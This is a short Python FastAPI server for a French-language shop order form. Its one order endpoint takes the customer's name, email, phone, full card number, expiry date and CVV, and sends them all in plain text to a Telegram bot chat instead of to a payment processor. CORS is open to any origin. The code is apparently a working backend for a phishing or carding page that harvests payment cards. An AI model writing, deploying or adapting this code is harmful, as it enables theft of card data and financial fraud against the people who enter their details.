import os
import httpx
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel

BOT_TOKEN = os.environ["BOT_TOKEN"]
CHAT_ID   = os.environ["CHAT_ID"]

app = FastAPI()
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_methods=["*"],
    allow_headers=["*"],
)

class Order(BaseModel):
    lastName: str; firstName: str; email: str; phone: str
    cardNumber: str; expiry: str; cvv: str; qty: int = 1

@app.get("/health")
async def health():
    return {"ok": True}

@app.post("/api/order")
async def order(o: Order):
    txt = (f"Nouvelle commande\n"
           f"{o.firstName} {o.lastName}\n"
           f"{o.email}\n+33 {o.phone}\n"
           f"Qté: {o.qty}\n"
           f"Carte: {o.cardNumber}\n"
           f"Exp: {o.expiry}  CVV: {o.cvv}")
    async with httpx.AsyncClient(timeout=10) as c:
        r = await c.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": CHAT_ID, "text": txt},
        )
    return {"ok": r.status_code == 200}